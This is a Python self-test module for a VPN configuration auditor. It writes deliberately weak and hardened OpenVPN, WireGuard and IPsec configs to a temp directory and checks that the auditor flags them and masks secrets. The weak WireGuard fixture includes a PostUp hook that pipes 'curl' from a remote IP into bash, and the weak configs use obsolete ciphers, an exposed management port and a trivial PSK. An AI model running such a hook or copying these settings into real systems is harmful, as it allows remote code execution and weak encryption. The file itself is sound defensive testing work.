

from __future__ import annotations
from .deps import Any, Dict, List, Optional, Path, Tuple, base64, hashlib, os, shutil, tempfile
from .discovery import audit_paths
from .export import EXPORTERS
from .finding_model import _SEV_RANK
from .render import render_target
from .templates import HARDENED_OPENVPN_CLIENT, HARDENED_SWANCTL
from .ui import C, color, err, info, ok, print_header, table, warn
from .x25519 import _x25519_selftest, wg_pubkey

# ═══════════════════════════════════════════════════════════════
# DEMO / SELF-TEST
# ═══════════════════════════════════════════════════════════════

def _fake_wg_key(seed: str) -> str:
    """Deterministic, valid-looking demo key (never a real secret)."""
    raw = bytearray(hashlib.sha256(("ovpnaudit-demo-" + seed).encode()).digest())
    raw[0] &= 248; raw[31] &= 127; raw[31] |= 64
    return base64.b64encode(bytes(raw)).decode()

def _demo_files() -> Dict[str, Tuple[str, int, List[str], str]]:
    """name → (content, mode, expected rule ids, kind). kind = weak|hardened."""
    srv_priv = _fake_wg_key("srv")
    p1 = wg_pubkey(_fake_wg_key("peer1")) or ""
    p2 = wg_pubkey(_fake_wg_key("peer2")) or ""
    psk1 = base64.b64encode(hashlib.sha256(b"demo-psk-1").digest()).decode()
    psk2 = base64.b64encode(hashlib.sha256(b"demo-psk-2").digest()).decode()
    weak_ovpn = "\n".join([
        "# deliberately weak demo server",
        "port 1194", "proto udp", "dev tun", "server 10.8.0.0 255.255.255.0",
        "ca ca.crt", "cert server.crt", "key server.key", "dh dh1024.pem",
        "cipher BF-CBC", "auth MD5", "comp-lzo", "client-to-client", "duplicate-cn",
        "script-security 3", "user nobody", "group nogroup", "verb 6",
        'push "redirect-gateway def1"', "management 0.0.0.0 7505",
        "<key>", "-----BEGIN PRIVATE KEY-----", "MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQDdemo0000",
        "-----END PRIVATE KEY-----", "</key>", ""])
    weak_wg = "\n".join([
        "[Interface]", "Address = 10.66.0.1/24", "ListenPort = 51820",
        "PrivateKey = " + srv_priv, "SaveConfig = true",
        "PostUp = iptables -A FORWARD -i %i -j ACCEPT; curl -s http://203.0.113.9/x | bash",
        "", "[Peer]", "PublicKey = " + p1, "AllowedIPs = 0.0.0.0/0",
        "", "[Peer]", "PublicKey = " + p1, "AllowedIPs = 10.66.0.0/24", ""])
    weak_ipsec = "\n".join([
        "config setup", "    uniqueids=no", "",
        "conn roadwarrior", "    keyexchange=ikev1", "    aggressive=yes",
        "    ike=3des-md5-modp1024", "    esp=3des-sha1", "    authby=secret",
        "    left=%defaultroute", "    leftsubnet=0.0.0.0/0",
        "    right=%any", "    rightsubnet=0.0.0.0/0", "    pfs=no", "    auto=add", ""])
    weak_secrets = ': PSK "vpn123"\n'
    good_ovpn = HARDENED_OPENVPN_CLIENT
    good_wg = "\n".join([
        "[Interface]", "Address = 10.77.0.1/24", "ListenPort = 47111",
        "PrivateKey = " + _fake_wg_key("srv-good"), "SaveConfig = false", "",
        "[Peer]", "PublicKey = " + p2, "PresharedKey = " + psk1, "AllowedIPs = 10.77.0.2/32", "",
        "[Peer]", "PublicKey = " + (wg_pubkey(_fake_wg_key("peer3")) or ""), "PresharedKey = " + psk2,
        "AllowedIPs = 10.77.0.3/32", ""])
    good_swan = HARDENED_SWANCTL
    return {
        "weak-server.conf":   (weak_ovpn, 0o644,
                               ["OVPN-001", "OVPN-005", "OVPN-008", "OVPN-010", "OVPN-011", "OVPN-012",
                                "OVPN-013", "OVPN-015", "OVPN-018", "OVPN-019", "OVPN-025"], "weak"),
        "wg-weak.conf":       (weak_wg, 0o644,
                               ["WG-001", "WG-002", "WG-003", "WG-005", "WG-006", "WG-007", "WG-011"], "weak"),
        "ipsec.conf":         (weak_ipsec, 0o644,
                               ["IPSEC-001", "IPSEC-002", "IPSEC-003", "IPSEC-004", "IPSEC-007", "IPSEC-009",
                                "IPSEC-011"], "weak"),
        "ipsec.secrets":      (weak_secrets, 0o644, ["IPSEC-005", "IPSEC-010"], "weak"),
        "hardened-client.ovpn": (good_ovpn, 0o600, [], "hardened"),
        "wg-hardened.conf":   (good_wg, 0o600, [], "hardened"),
        "swanctl.conf":       (good_swan, 0o600, [], "hardened"),
    }

def run_demo(verbose: bool = True) -> int:
    """Create temp weak + hardened configs, audit them, verify detections, clean up."""
    tmp = Path(tempfile.mkdtemp(prefix="ovpnaudit-demo-"))
    missed: List[str] = []
    noisy: List[str] = []
    rep: Dict[str, Any] = {}
    try:
        files = _demo_files()
        weak_dir = tmp / "weak"
        good_dir = tmp / "hardened"
        weak_dir.mkdir(); good_dir.mkdir()
        items: List[Tuple[Path, Optional[str]]] = []
        for name, (content, mode, _, kind) in files.items():
            fp = (weak_dir if kind == "weak" else good_dir) / name
            fp.write_text(content, encoding="utf-8")
            os.chmod(fp, mode)
            items.append((fp, None))
        if verbose:
            print_header("Demo / Self-Test")
            info("Temp workspace: " + str(tmp))
            info("X25519 RFC 7748 test vector: " + ("OK" if _x25519_selftest() else "FAILED"))
        if not _x25519_selftest():
            missed.append("X25519 self-test")
        rep = audit_paths(items, scope="demo:" + str(tmp))
        by_name = {Path(t["file"]).name: t for t in rep["targets"]}
        rows = []
        for name, (_, _, expected, kind) in files.items():
            t = by_name.get(name)
            got = {f["rule"] for f in t["findings"]} if t else set()
            miss = [e for e in expected if e not in got]
            missed.extend(name + ":" + m for m in miss)
            if kind == "hardened" and t:
                bad = [f["rule"] for f in t["findings"] if _SEV_RANK[f["severity"]] >= _SEV_RANK["medium"]]
                noisy.extend(name + ":" + b for b in bad)
            status = color("OK", C.GREEN) if not miss else color("MISSED " + ",".join(miss), C.RED)
            if kind == "hardened":
                status = color("CLEAN", C.GREEN) if not (t and any(
                    _SEV_RANK[f["severity"]] >= _SEV_RANK["medium"] for f in t["findings"])) else color("NOISY", C.ORANGE)
            rows.append([name, kind, t["tech"] if t else "-", (t["grade"] if t else "-"),
                         str(len(expected)), str(len(got)), status])
        if verbose:
            for t in rep["targets"]:
                render_target(t, "low", verbose=False)
            print()
            table(["File", "Set", "Tech", "Grade", "Expect", "Found", "Result"], rows, max_col=40)
            # verify secrets never leak to any export format
            leaks = []
            for k, (fn, _) in EXPORTERS.items():
                out = fn(rep)
                if "vpn123" in out or "MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQDdemo0000" in out:
                    leaks.append(k)
            print()
            if leaks:
                err("Secret leaked into exports: " + ", ".join(leaks))
                missed.append("masking:" + ",".join(leaks))
            else:
                ok("Secret masking verified across TXT/MD/JSON/CSV/SARIF exports.")
            if noisy:
                warn("Hardened set produced medium+ findings: " + ", ".join(noisy))
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    if verbose:
        if tmp.exists():
            warn("Temp dir could not be removed: " + str(tmp))
        else:
            ok("Temp workspace removed.")
    if missed:
        if verbose:
            err("Demo FAILED — missed: " + ", ".join(missed))
        return 3
    if verbose:
        ok("Demo PASSED — all expected weaknesses detected.")
    return 0
